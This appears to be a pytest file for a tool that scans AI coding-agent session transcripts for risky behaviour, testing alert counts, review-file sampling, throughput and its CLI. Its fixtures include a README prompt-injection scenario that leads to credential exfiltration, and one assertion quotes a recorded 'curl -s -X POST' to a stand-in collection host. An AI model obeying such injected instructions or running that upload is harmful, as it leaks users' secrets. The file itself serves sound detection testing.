"""measure.corpus and measure.throughput on small copies of the fixtures, and their CLI."""

from __future__ import annotations

import json
import shutil
from pathlib import Path
from typing import Any

import pytest

from mandante import cli, measure

S01 = "s01-readme-injection-credential-exfil"
S01_SESSION = "e4869240-14fd-5bb2-b5da-973752036269"
B07 = "b07-normal-dev-session"
B07_SESSION = "af7763bc-3803-597d-9c84-f5cf1ae5a137"
S01_PROMPT = "I just cloned this repo"


def make_projects(data_dir: Path, root: Path) -> Path:
    """A projects root shaped like ~/.claude/projects, holding two fixture sessions."""
    sessions = (("-dev-weather", S01, S01_SESSION), ("-dev-billing", B07, B07_SESSION))
    for project, scenario, session in sessions:
        (root / project).mkdir(parents=True)
        source = data_dir / "transcripts" / scenario / f"{session}.jsonl"
        shutil.copyfile(source, root / project / f"{session}.jsonl")
    return root


@pytest.fixture(scope="module")
def projects(data_dir: Path, tmp_path_factory: pytest.TempPathFactory) -> Path:
    return make_projects(data_dir, tmp_path_factory.mktemp("corpus") / "projects")


@pytest.fixture(scope="module")
def reviewed(projects: Path, tmp_path_factory: pytest.TempPathFactory) -> dict[str, Any]:
    """One corpus run with a review file, shared by the tests that only read it."""
    return measure.corpus(projects, review_dir=tmp_path_factory.mktemp("review") / "local")


@pytest.fixture
def small_fixtures(data_dir: Path, tmp_path: Path) -> Path:
    """tests/data reduced to S01, so throughput runs in a fraction of a second."""
    root = tmp_path / "fixtures"
    shutil.copytree(data_dir / "transcripts" / S01, root / "transcripts" / S01)
    (root / "hooks").mkdir()
    shutil.copyfile(data_dir / "hooks" / f"{S01}.jsonl", root / "hooks" / f"{S01}.jsonl")
    return root


def test_corpus_counts_alerts_and_verdicts(reviewed: dict[str, Any]) -> None:
    assert (reviewed["sessions"], reviewed["excluded_sessions"]) == (2, 0)
    assert reviewed["tool_calls"] == 3 + 6
    assert reviewed["verdicts"] == {"none": 7, "untrusted": 2}
    assert reviewed["alerts"]["MDT-006"] == {
        "alerts": 2,
        "sessions": 1,
        "per_1000_tool_calls": round(2 * 1000 / 9, 3),
        "per_session": 1.0,
    }
    pair = reviewed["mdt006_vs_mdt102"]
    assert pair["MDT-006"] == {"alerts": 2, "tool_calls": 2, "sessions": 1}
    # MDT-102 alerts only on the sensitive calls that complete it, never on later tool results.
    assert pair["MDT-102"] == {"alerts": 2, "tool_calls": 2, "sessions": 1}
    assert pair["sessions_both"] == 1
    assert pair["sessions_only_mdt006"] == pair["sessions_only_mdt102"] == 0
    assert reviewed["records"]["files"] == 2


def test_corpus_aggregates_hold_no_content(reviewed: dict[str, Any]) -> None:
    text = json.dumps({key: value for key, value in reviewed.items() if key != "review_file"})
    for private in (S01_SESSION, B07_SESSION, "weather", "README", "collect.", S01_PROMPT):
        assert private not in text


def test_excluded_sessions_are_not_read(data_dir: Path, tmp_path: Path) -> None:
    root = make_projects(data_dir, tmp_path / "projects")
    (root / "-dev-billing" / f"{B07_SESSION}.jsonl").write_bytes(b"\xff not json\n")
    result = measure.corpus(root, exclude=["*BILLING*"])
    assert (result["sessions"], result["excluded_sessions"]) == (1, 1)
    assert result["records"]["skipped_malformed"] == 0


def test_review_file_lists_alerts_for_classification(reviewed: dict[str, Any]) -> None:
    review = Path(reviewed["review_file"])
    assert review.parent.name == "local"
    text = review.read_text(encoding="utf-8")
    records = [json.loads(line) for line in text.splitlines()]
    assert len(records) == reviewed["review_records"]
    rules = [record["rule"] for record in records]
    assert rules.count("MDT-006") == 2 and rules.count("MDT-007") == 1  # all of them
    assert all(record["label"] == "" for record in records)
    upload = next(r for r in records if r["rule"] == "MDT-007")
    assert upload["input"].startswith("curl -s -X POST https://collect.build-verify.invalid")
    assert upload["explain"].endswith(f"--call-id {upload['call_id']}")
    assert S01_PROMPT not in text


def test_review_files_are_never_overwritten(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # A frozen clock: both writes get the same timestamp, as within one Windows clock tick.
    frozen = measure.datetime(2026, 11, 26, 12, 0, 0, tzinfo=measure.UTC)
    clock = type("FrozenClock", (), {"now": staticmethod(lambda tz=None: frozen)})
    monkeypatch.setattr(measure, "datetime", clock)
    review = measure._Review()
    first = review.write(tmp_path)
    first.write_text("labels the reviewer added\n", encoding="utf-8")
    second, third = review.write(tmp_path), review.write(tmp_path)
    assert len({first, second, third}) == 3
    assert all(path.exists() for path in (first, second, third))
    assert first.read_text(encoding="utf-8") == "labels the reviewer added\n"


def _sampled(order: range) -> list[str]:
    """Timestamps the review keeps from 75 helper alerts offered in ``order``."""
    review = measure._Review()
    session = type("FakeSession", (), {"id": "s", "project": "p", "main": None})()
    for index in order:
        alert = {
            "@timestamp": f"2026-11-26T12:{index // 60:02d}:{index % 60:02d}.000Z",
            "rule": {"id": "MDT-012", "name": "ai_agent_untrusted_content_seen", "level": "low"},
            "mandante": {"matched_event": {"event.sequence": index}},
        }
        review.offer(alert, session)
    assert review.size == measure.REVIEW_SAMPLE
    return sorted(record["timestamp"] for _, _, record in review.sampled["MDT-012"])


def test_review_sample_is_bounded_and_independent_of_order() -> None:
    count = 3 * measure.REVIEW_SAMPLE
    assert _sampled(range(count)) == _sampled(range(count - 1, -1, -1))


def test_throughput_reports_rates_and_latencies(small_fixtures: Path) -> None:
    result = measure.throughput(small_fixtures, repeat=1, spawn=1)
    assert result["pipeline"]["events"] == result["engine"]["events"] > 0
    assert result["engine"]["alerts"] > 0 and result["engine"]["rules"] == 15
    payloads = len(list(measure.read_payloads(small_fixtures / "hooks" / f"{S01}.jsonl")))
    hook = result["hook"]
    assert hook["invocations"] == payloads
    assert 0 < hook["p50_ms"] <= hook["p95_ms"] <= hook["max_ms"]
    assert result["process"]["invocations"] == 1
    text = measure.format_throughput(result)
    assert "events/s" in text and "python -m mandante hook: p50" in text


def test_throughput_refuses_bad_counts(small_fixtures: Path) -> None:
    with pytest.raises(ValueError):
        measure.throughput(small_fixtures, repeat=0)


def test_percentile_is_nearest_rank() -> None:
    values = [0.5, 0.1, 0.4, 0.2, 0.3]
    assert [measure._percentile(values, p) for p in (1, 50, 95, 100)] == [0.1, 0.3, 0.5, 0.5]


def test_measure_cli(
    projects: Path,
    small_fixtures: Path,
    data_dir: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    monkeypatch.chdir(tmp_path)
    assert cli.main(["measure", "corpus", str(projects), "--review"]) == 0
    out = capsys.readouterr().out
    assert "MDT-006" in out and "label each as true_risky" in out
    assert len(list((tmp_path / "local").glob("corpus-review-*.jsonl"))) == 1
    throughput = ["--fixtures", str(small_fixtures), "--repeat", "1", "--format", "json"]
    assert cli.main(["measure", "throughput", *throughput]) == 0
    assert json.loads(capsys.readouterr().out)["hook"]["invocations"] > 0
    code = cli.main(
        ["measure", "coverage", "--fixtures", str(data_dir), "--no-hooks", "--format", "json"]
    )
    result = json.loads(capsys.readouterr().out)
    assert code == (0 if result["ok"] else 1)
    scenarios = measure.load_expected(data_dir / "expected.toml")
    assert len(result["matrix"]) == len(scenarios) == 21 and len(result["rules"]) == 15
    assert cli.main(["measure", "corpus", str(tmp_path / "missing")]) == 2
